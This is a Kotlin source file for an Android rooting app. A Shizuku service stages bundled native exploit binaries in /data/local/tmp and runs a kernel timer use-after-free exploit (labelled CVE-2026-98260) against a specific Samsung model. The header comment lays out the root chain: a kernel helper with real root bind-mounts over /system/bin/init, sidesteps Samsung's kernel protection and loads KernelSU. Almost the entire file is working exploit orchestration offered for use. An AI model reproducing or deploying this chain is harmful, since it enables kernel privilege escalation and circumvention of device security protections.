package com.roottimer.app

import android.content.Context
import android.os.Process
import android.os.SystemClock
import java.io.File
import java.io.IOException
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean

/**
 * Shizuku UserService: runs the CVE-2026-98260 timer exploit as the shell user.
 *
 * A366E chain (SM-A366E / A366EXXUCDZIF / 6.6.118):
 *  1. stage from the APK: libtimer.so, libmntexec.so, libksud_sam22.so,
 *     libksud.so (fallback) into /data/local/tmp/samtimer
 *  2. quiet gate: wait for uptime >= 5 min and 1-min load <= 6
 *  3. run the payload in "umhpipe" mode from /data/local/tmp (the KDP-tested
 *     path; the app native-library dir is not trusted for exec)
 *  4. the UMH helper (real root, u:r:kernel:s0) binds mntexec over
 *     /system/bin/logcat, mntexec binds ksud over /system/bin/init and execs
 *     it; ksud late-loads the Samsung KernelSU v2.2 module (ksud_sam22).
 *
 * Root is per-boot. After a successful run the exploit parks (keeps the
 * stale timer node and the pipe page alive); never force-stop it.
 */
class RootService(private val context: Context) : IRootService.Stub() {

    private val running = AtomicBoolean(false)

    companion object {
        private const val WORK_DIR = "/data/local/tmp/samtimer"
        private const val KSUD_STAGE_PATH = "/data/local/tmp/.ksud-stage"
        private const val TRACE_BUF = "/sys/kernel/tracing/buffer_size_kb"
        private const val INJECT_TIMEOUT_SEC = 420L
        /** One run per boot: e12 starts reliably around 5-10 min uptime. */
        private const val MIN_UPTIME_SEC = 300L
        /** If the system never quiets down, start anyway at this uptime. */
        private const val FORCE_UPTIME_SEC = 600L
        private const val MAX_SETTLE_WAIT_SEC = 900L
        private const val MAX_LOAD1 = 8.0
        private const val BOOT_ID = "/proc/sys/kernel/random/boot_id"
    }

    override fun isReady(): Boolean {
        val uid = Process.myUid()
        return uid == 2000 || uid == 0
    }

    /** True when the KernelSU module is live in /proc/modules (shell can read it). */
    override fun isRooted(): Boolean = try {
        File("/proc/modules").useLines { lines ->
            lines.any { it.startsWith("kernelsu ") }
        }
    } catch (_: Exception) {
        false
    }

    override fun destroy() {}

    override fun runExploit(callback: IRootCallback?) {
        if (callback == null) return
        if (!running.compareAndSet(false, true)) {
            callback.onLog("error: another run is already in progress")
            callback.onComplete(1, false)
            return
        }
        Thread({
            val ksuLoaded = AtomicBoolean(false)
            var exitCode = 1
            try {
                exitCode = runChain(callback, ksuLoaded)
            } catch (e: Exception) {
                runCatching { callback.onLog("error: ${e.message}") }
            } finally {
                runCatching { callback.onComplete(exitCode, ksuLoaded.get()) }
                running.set(false)
            }
        }, "rt-runner").start()
    }

    private fun log(callback: IRootCallback, line: String) {
        runCatching { callback.onLog(line) }
    }

    private fun readUptimeSec(): Long = try {
        File("/proc/uptime").readText().trim().substringBefore(' ').toDouble().toLong()
    } catch (_: Exception) {
        -1L
    }

    private fun readLoad1(): Double = try {
        File("/proc/loadavg").readText().trim().substringBefore(' ').toDouble()
    } catch (_: Exception) {
        -1.0
    }

    /** Quiet gate: early runs lose the UAF race. Fail-closed on unreadable
     *  load, but do not wait forever. */
    private fun waitQuiet(callback: IRootCallback): Boolean {
        val deadline = SystemClock.elapsedRealtime() + MAX_SETTLE_WAIT_SEC * 1000L
        while (true) {
            val up = readUptimeSec()
            val load = readLoad1()
            if (up >= MIN_UPTIME_SEC && load >= 0.0 && load <= MAX_LOAD1) {
                log(callback, "quiet gate ok (uptime=${up}s load1=$load)")
                return true
            }
            if (up >= FORCE_UPTIME_SEC) {
                log(callback, "quiet gate: uptime=${up}s reached, starting (load1=$load)")
                return true
            }
            if (SystemClock.elapsedRealtime() >= deadline) {
                log(callback, "quiet gate timeout (uptime=${up}s load1=$load); running anyway")
                return true
            }
            log(callback, "quiet gate: uptime=${up}s load1=$load " +
                "(need >=${MIN_UPTIME_SEC}s and <=${MAX_LOAD1}, force at ${FORCE_UPTIME_SEC}s)")
            Thread.sleep(5_000L)
        }
    }

    private fun bootId(): String? = try {
        File(BOOT_ID).readText().trim().ifEmpty { null }
    } catch (_: Exception) {
        null
    }

    private fun alreadyRanThisBoot(): Boolean {
        val id = bootId() ?: return false
        val f = File(WORK_DIR, ".ran_boot_id")
        return try {
            f.isFile && f.readText().trim() == id
        } catch (_: Exception) {
            false
        }
    }

    private fun markRanThisBoot() {
        val id = bootId() ?: return
        runCatching {
            File(WORK_DIR, ".ran_boot_id").writeText("$id\n")
        }
    }

    private fun stage(src: File, dst: File, callback: IRootCallback): Boolean {
        return try {
            src.copyTo(dst, overwrite = true)
            dst.setExecutable(true, false)
            true
        } catch (e: IOException) {
            log(callback, "warn: stage ${dst.name} failed (${e.message})")
            false
        }
    }

    private fun runChain(
        callback: IRootCallback,
        ksuLoaded: AtomicBoolean,
    ): Int {
        val uid = Process.myUid()
        if (uid != 2000 && uid != 0) {
            log(callback, "error: not running as shell/root (uid=$uid)")
            return 1
        }
        log(callback, "shell context ok (uid=$uid)")

        if (isRooted()) {
            ksuLoaded.set(true)
            log(callback, "KernelSU already live - nothing to do")
            return 0
        }
        if (alreadyRanThisBoot()) {
            log(callback, "error: the exploit already ran this boot - reboot first")
            return 3
        }

        val nativeDir = File(context.applicationInfo.nativeLibraryDir)
        val timerSrc = File(nativeDir, "libtimer.so")
        val ksudSrc = File(nativeDir, "libksud.so")
        val samSrc = File(nativeDir, "libksud_sam22.so")
        val mntSrc = File(nativeDir, "libmntexec.so")
        if (!timerSrc.isFile) {
            log(callback, "error: exploit binary missing: ${timerSrc.absolutePath}")
            return 1
        }

        val workDir = File(WORK_DIR)
        if (!(workDir.isDirectory || workDir.mkdirs())) {
            log(callback, "error: cannot create $WORK_DIR")
            return 1
        }

        // A366E: the exploit prefers ksud_sam22 and needs mntexec.  The
        // generic libksud.so stays as the fallback for the e1s profile.
        val timer = File(workDir, "timer_a366e")
        if (!stage(timerSrc, timer, callback)) return 1
        log(callback, "staged timer (${timer.length()} bytes)")
        if (ksudSrc.isFile) {
            stage(ksudSrc, File(workDir, "ksud"), callback)
        }
        if (samSrc.isFile) {
            stage(samSrc, File(workDir, "ksud_sam22"), callback)
            runCatching {
                samSrc.copyTo(File(KSUD_STAGE_PATH), overwrite = true)
                File(KSUD_STAGE_PATH).setExecutable(true, false)
            }
            log(callback, "staged samsung ksud (${samSrc.length()} bytes)")
        } else {
            log(callback, "warn: libksud_sam22.so missing; Samsung late-load will fail")
        }
        if (mntSrc.isFile) {
            stage(mntSrc, File(workDir, "mntexec"), callback)
            log(callback, "staged mntexec (${mntSrc.length()} bytes)")
        } else {
            log(callback, "warn: libmntexec.so missing; KDP-safe exec unavailable")
        }

        // Legacy e1s path uses uhexec as the UMH binary; harmless on A366E.
        if (ksudSrc.isFile) {
            runCatching { timerSrc.copyTo(File(workDir, "uhexec"), overwrite = true) }
        }

        runCatching {
            File(TRACE_BUF).writeText("8192\n")
            log(callback, "trace buffer set to 8192kB")
        }.onFailure {
            log(callback, "warn: trace buffer write failed (${it.message})")
        }

        if (!waitQuiet(callback)) return 1

        // One run per boot: the timer UAF consumes its one-shot state.
        markRanThisBoot()
        log(callback, "starting exploit (umhpipe mode)...")
        val proc = ProcessBuilder(timer.absolutePath, "umhpipe")
            .directory(workDir)
            .redirectErrorStream(true)
            .start()

        val parkedMiss = AtomicBoolean(false)
        val reader = Thread({
            try {
                proc.inputStream.bufferedReader().useLines { lines ->
                    for (line in lines) {
                        log(callback, line)
                        if (line.contains("KSU_LOADED")) ksuLoaded.set(true)
                        if (line.contains("burst missed") ||
                            line.contains("parking (no repair")
                        ) {
                            parkedMiss.set(true)
                        }
                    }
                }
            } catch (_: Exception) {
            }
        }, "rt-tailer")
        reader.isDaemon = true
        reader.start()

        val deadline = SystemClock.elapsedRealtime() + INJECT_TIMEOUT_SEC * 1000L
        while (SystemClock.elapsedRealtime() < deadline) {
            if (proc.waitFor(500, TimeUnit.MILLISECONDS)) {
                val rc = proc.exitValue()
                log(callback, "exploit finished rc=$rc")
                return if (ksuLoaded.get()) 0 else rc
            }
            if (ksuLoaded.get()) {
                log(callback, "KSU module live; exploit parked holding the pipe page")
                return 0
            }
            if (parkedMiss.get()) {
                log(callback, "plant missed; exploit parked - hard reset before retrying")
                return 2
            }
        }

        if (ksuLoaded.get()) return 0
        log(callback, "error: exploit did not finish in ${INJECT_TIMEOUT_SEC}s (left running)")
        return 4
    }
}
